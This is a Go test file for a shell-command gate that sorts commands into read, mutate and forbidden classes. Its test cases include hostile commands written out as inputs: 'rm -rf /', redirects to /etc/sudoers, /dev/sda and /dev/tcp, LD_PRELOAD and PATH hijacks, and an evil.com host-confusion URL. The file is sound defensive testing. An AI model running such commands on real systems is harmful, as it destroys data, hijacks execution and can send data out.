// gate_test.go: базовые тесты AST, редиректов, stdin и фикстур правил.
package gate

import "testing"

func TestClassifyAST(t *testing.T) {
	cases := []struct {
		name    string
		command string
		want    Class
	}{
		{"read compound", "cat /etc/hosts && systemctl status nginx", Read},
		{"read diagnostics", `uptime; echo "---"; whoami; id; date -u`, Read},
		{"read pipeline", "cat /etc/hosts | head -n 5", Read},
		{"read subshell pipeline", "(ss -ltnp || netstat -ltnp) | head -20", Read},
		{"read if test", "if test -f /etc/nginx/nginx.conf; then cat /etc/nginx/nginx.conf; fi", Read},
		{"read loop", "for x in a; do cat /etc/hosts; done", Read},
		{"read test clause", "[[ -f /etc/hosts ]]", Read},
		{"dynamic read substitution fail-closed", "cat $(systemctl show nginx)", Mutate},
		{"mutate substitution", "cat $(unknown-tool)", Mutate},
		{"read or unknown", "cat /etc/hosts || systemctl list-dependencies nginx", Mutate},
		{"unknown command", "unknown-tool --flag", Mutate},
		{"assignment only", "FOO=bar", Mutate},
		{"syntax error", "cat 'unterminated", Forbidden},
		{"empty", "   ", Mutate},
		{"nested awk interpreter", "echo ok; if true; then awk '{print}' /etc/hosts; fi", Forbidden},
		{"nested forbidden", "(cat /etc/hosts && rm -rf /)", Forbidden},
		{"shell state assignment", `for f in a b; do echo "$f"; done; x=1`, Mutate},
		{"function declaration", "f() { cat /etc/hosts; }", Mutate},
		{"arithmetic", "((x=1))", Mutate},
		{"dynamic command", "$CMD", Forbidden},
		{"background", "cat /etc/hosts &", Mutate},
		{"select", "select x in a; do cat \"$x\"; done", Forbidden},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := Classify(tc.command)
			if got.Class != tc.want {
				t.Fatalf("Classify(%q) = %s (%s), want %s", tc.command, got.Class, got.Rule, tc.want)
			}
		})
	}
}

func TestRedirects(t *testing.T) {
	cases := []struct {
		command string
		want    Class
	}{
		{"cat /etc/nginx/nginx.conf > /tmp/nginx.bak", Mutate},
		{"cat /etc/nginx/nginx.conf >> /tmp/nginx.bak", Mutate},
		{"cat /etc/nginx/nginx.conf >| /tmp/nginx.bak", Mutate},
		{"cat /etc/nginx/nginx.conf &> /tmp/nginx.bak", Mutate},
		{"cat /etc/nginx/nginx.conf <> /tmp/nginx.bak", Mutate},
		{"cat /etc/nginx/nginx.conf >& /tmp/nginx.bak", Mutate},
		{"cat /etc/nginx/nginx.conf <<'EOF'\nconf\nEOF", Read},
		{"tee /etc/cron.d/backup <<'EOF'\n* * * * * root true\nEOF", Mutate},
		{"cat /etc/nginx/nginx.conf 2>&1", Read},
		{"cat /etc/nginx/nginx.conf >&2", Read},
		{"cat /etc/nginx/nginx.conf < /etc/hosts", Read},
		{"cat /etc/nginx/nginx.conf 2>/dev/null", Read},
		{"cat /etc/nginx/nginx.conf > /dev/null", Read},
		{"cat /etc/nginx/nginx.conf > /etc/sudoers", Forbidden},
		{"cat /etc/nginx/nginx.conf > /dev/sda", Forbidden},
		{"cat /etc/nginx/nginx.conf > /dev/tcp/1.2.3.4/80", Forbidden},
		{"cat /etc/nginx/nginx.conf > $OUT", Mutate},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != tc.want {
			t.Fatalf("Classify(%q) = %s (%s), want %s", tc.command, got.Class, got.Rule, tc.want)
		}
	}
}

func TestAssignments(t *testing.T) {
	cases := []struct {
		command string
		want    Class
	}{
		{"PATH=/tmp cat /etc/hosts", Forbidden},
		{"LD_PRELOAD=/tmp/x.so cat /etc/hosts", Forbidden},
		{"FOO=bar cat /etc/hosts", Mutate},
		{"LANG=C grep error /var/log/nginx/error.log", Read},
		{"PATH=/tmp", Forbidden},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != tc.want {
			t.Fatalf("Classify(%q) = %s (%s), want %s", tc.command, got.Class, got.Rule, tc.want)
		}
	}
}

func TestStdinRules(t *testing.T) {
	cases := []struct {
		command string
		want    Class
	}{
		{"cat /etc/hosts", Read},
		{"cat", Forbidden},
		{"cat -", Forbidden},
		{"cat /dev/stdin", Forbidden},
		{"cat $FILE", Mutate},
		{"cat $(systemctl show nginx)", Mutate},
		{"cat /etc/hosts | head -n 5", Read},
		{"head -n 20 /var/log/nginx/error.log", Read},
		{"head -n 20", Forbidden},
		{"head -n 20 < /etc/hosts", Read},
		{"head -n 20 <<< 'x'", Read},
		{"tail -n 50 /var/log/nginx/error.log", Read},
		{"tail", Forbidden},
		{"wc -l", Forbidden},
		{"wc -l /var/log/nginx/error.log", Read},
		{"wc --files0-from -", Forbidden},
		{"grep error", Forbidden},
		{"grep error /var/log/nginx/error.log", Read},
		{"grep -e error /var/log/nginx/error.log", Read},
		{"grep $PATTERN /var/log/nginx/error.log", Read},
		{"grep error $FILE", Mutate},
		{"grep -R . /home/ops", Mutate},
		{"grep -r error /home/ops", Mutate},
		{"grep -Rn error /home/ops", Mutate},
		{"grep --recursive error /home/ops", Mutate},
		{"grep --dereference-recursive error /home/ops", Mutate},
		{"grep --rec error /home/ops", Mutate},
		{"grep -sR error /home/ops", Mutate},
		{"sudo -n grep -R error /home/ops", Mutate},
		{"grep -d recurse error /home/ops", Mutate},
		{"grep --directories=recurse error /home/ops", Mutate},
		{"grep ${NIGHT_SHIFT_FLAGS:--R .} /home/ops", Mutate},
		{"grep $(echo -R .) /home/ops", Mutate},
		{"grep foo$(echo ' -R') /home/ops", Mutate},
		{"journalctl -u nginx -n 100 | grep error", Read},
		{"journalctl -u nginx -n 50 --no-pager", Read},
		{"journalctl -f --no-pager", Forbidden},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != tc.want {
			t.Errorf("Classify(%q) = %s (%s), want %s", tc.command, got.Class, got.Rule, tc.want)
		}
	}
}

func TestDefaultRuleFixtures(t *testing.T) {
	fixtures := map[string]string{
		"read-ls":                          "ls -la /etc",
		"read-cat":                         "cat /etc/hosts",
		"read-head":                        "head -n 10 /var/log/syslog",
		"read-tail":                        "tail -n 50 /var/log/nginx/error.log",
		"read-stat":                        "stat /etc/hosts",
		"read-wc":                          "wc -l /var/log/nginx/error.log",
		"read-du":                          "du -sh /var/log",
		"read-df":                          "df -h",
		"read-readlink":                    "readlink -f /etc/nginx/nginx.conf",
		"read-realpath":                    "realpath /etc/nginx/nginx.conf",
		"read-file":                        "file /var/log/nginx/error.log",
		"read-grep":                        "grep -n error /var/log/nginx/error.log",
		"read-find":                        "find /etc/nginx -name '*.conf'",
		"read-ps":                          "ps aux",
		"read-pgrep":                       "pgrep nginx",
		"read-pidof":                       "pidof nginx",
		"read-ss":                          "ss -lntp",
		"read-netstat":                     "netstat -lntp",
		"read-uname":                       "uname -a",
		"read-lsb-release":                 "lsb_release -a",
		"read-systemd-analyze":             "systemd-analyze verify nginx.service",
		"read-journalctl":                  "journalctl -u nginx -n 100",
		"read-journalctl-no-pager":         "journalctl -u nginx -n 50 --no-pager",
		"read-systemctl-status":            "systemctl status nginx",
		"read-systemctl-show":              "systemctl show nginx",
		"read-systemctl-cat":               "systemctl cat nginx",
		"read-systemctl-is-active":         "systemctl is-active nginx",
		"read-systemctl-is-enabled":        "systemctl is-enabled nginx",
		"read-systemctl-is-failed":         "systemctl is-failed nginx",
		"read-systemctl-is-system-running": "systemctl is-system-running",
		"read-systemctl-list-units":        "systemctl list-units --type=service",
		"read-systemctl-list-unit-files":   "systemctl list-unit-files",
		"read-systemctl-list-timers":       "systemctl list-timers",
		"read-systemctl-list-sockets":      "systemctl list-sockets",
		"read-systemctl-list-jobs":         "systemctl list-jobs",
		"read-systemctl-show-environment":  "systemctl show-environment",
		"read-systemctl-get-default":       "systemctl get-default",
		"read-nginx-test":                  "nginx -t",
		"read-curl-local":                  "curl -s http://127.0.0.1:8080/health",
		"read-openssl-x509":                "openssl x509 -in /etc/ssl/certs/ca-certificates.crt -noout",
		"read-openssl-version":             "openssl version",
		"read-openssl-ciphers":             "openssl ciphers",
		"read-openssl-s-client":            "openssl s_client -connect 127.0.0.1:443",
		"read-openssl-verify":              "openssl verify cert.pem",
		"read-openssl-crl":                 "openssl crl -in crl.pem -noout",
		"read-ip-a":                        "ip a",
		"read-ip-addr":                     "ip addr",
		"read-ip-address":                  "ip address",
		"read-ip-r":                        "ip r",
		"read-ip-route":                    "ip route",
		"read-ip-link":                     "ip link",
		"read-ip-neigh":                    "ip neigh",
		"read-crontab-list":                "crontab -l",
		"read-hostnamectl-bare":            "hostnamectl",
		"read-hostnamectl-status":          "hostnamectl status",
		"read-hostnamectl-show":            "hostnamectl show",
		"read-uptime":                      "uptime",
		"read-whoami":                      "whoami",
		"read-id":                          "id",
		"read-echo":                        "echo hello",
		"read-date":                        "date -u",
		"read-test":                        "test -f /etc/nginx/nginx.conf",
		"read-bracket":                     "[ -f /etc/nginx/nginx.conf ]",
		"read-true":                        "true",
		"read-false":                       "false",
	}
	ruleNames := make(map[string]bool, len(defaultEngine.rules))
	for _, rule := range defaultEngine.rules {
		ruleNames[rule.Name] = true
		command, ok := fixtures[rule.Name]
		if !ok {
			t.Errorf("rule %q has no fixture", rule.Name)
			continue
		}
		got := defaultEngine.Classify(command)
		if got.Class != rule.Class {
			t.Errorf("fixture %q for %q: class = %s, want %s", command, rule.Name, got.Class, rule.Class)
		}
		if got.Rule != rule.Name {
			t.Errorf("fixture %q for %q: matched rule %q", command, rule.Name, got.Rule)
		}
	}
	for name := range fixtures {
		if !ruleNames[name] {
			t.Errorf("fixture %q references unknown rule", name)
		}
	}
}

func TestParseRuleSetRejectsInvalid(t *testing.T) {
	bad := []string{
		`{"read":[{"argv_prefix":[]}]}`,
		`{"read":[{"name":"x","argv_prefix":["ls"],"unknown":true}]}`,
		`{"read":[{"name":"x","argv_prefix":["ls"]}],"forbid":[{"name":"x","argv_prefix":["rm"]}]}`,
		`{"read":[{"name":"x","argv_prefix":["ls"],"min_args":2,"max_args":1}]}`,
		`{"read":[{"name":"x","argv_prefix":["ls"],"min_args":-1}]}`,
		`{"read":[{"name":"x","argv_prefix":[""]}]}`,
		`{"read":[{"name":"x","argv_prefix":["ls"],"deny_flags":[""]}]}`,
		`not json`,
		`{"read":[]} {"read":[]}`,
	}
	for _, data := range bad {
		if _, err := parseRuleSet([]byte(data)); err == nil {
			t.Errorf("parseRuleSet(%s): expected error", data)
		}
	}
}

func TestURLHost(t *testing.T) {
	cases := []struct {
		raw  string
		host string
		ok   bool
	}{
		{"http://127.0.0.1:8080/health", "127.0.0.1", true},
		{"https://localhost/health", "localhost", true},
		{"localhost:8080/health", "localhost", true},
		{"[::1]:443/health", "::1", true},
		{"http://user@127.0.0.1/health", "127.0.0.1", true},
		{"http://127.0.0.1@evil.com/health", "evil.com", true},
		{"http://", "", false},
		{"", "", false},
	}
	for _, tc := range cases {
		host, ok := urlHost(tc.raw)
		if host != tc.host || ok != tc.ok {
			t.Errorf("urlHost(%q) = %q, %v; want %q, %v", tc.raw, host, ok, tc.host, tc.ok)
		}
	}
}
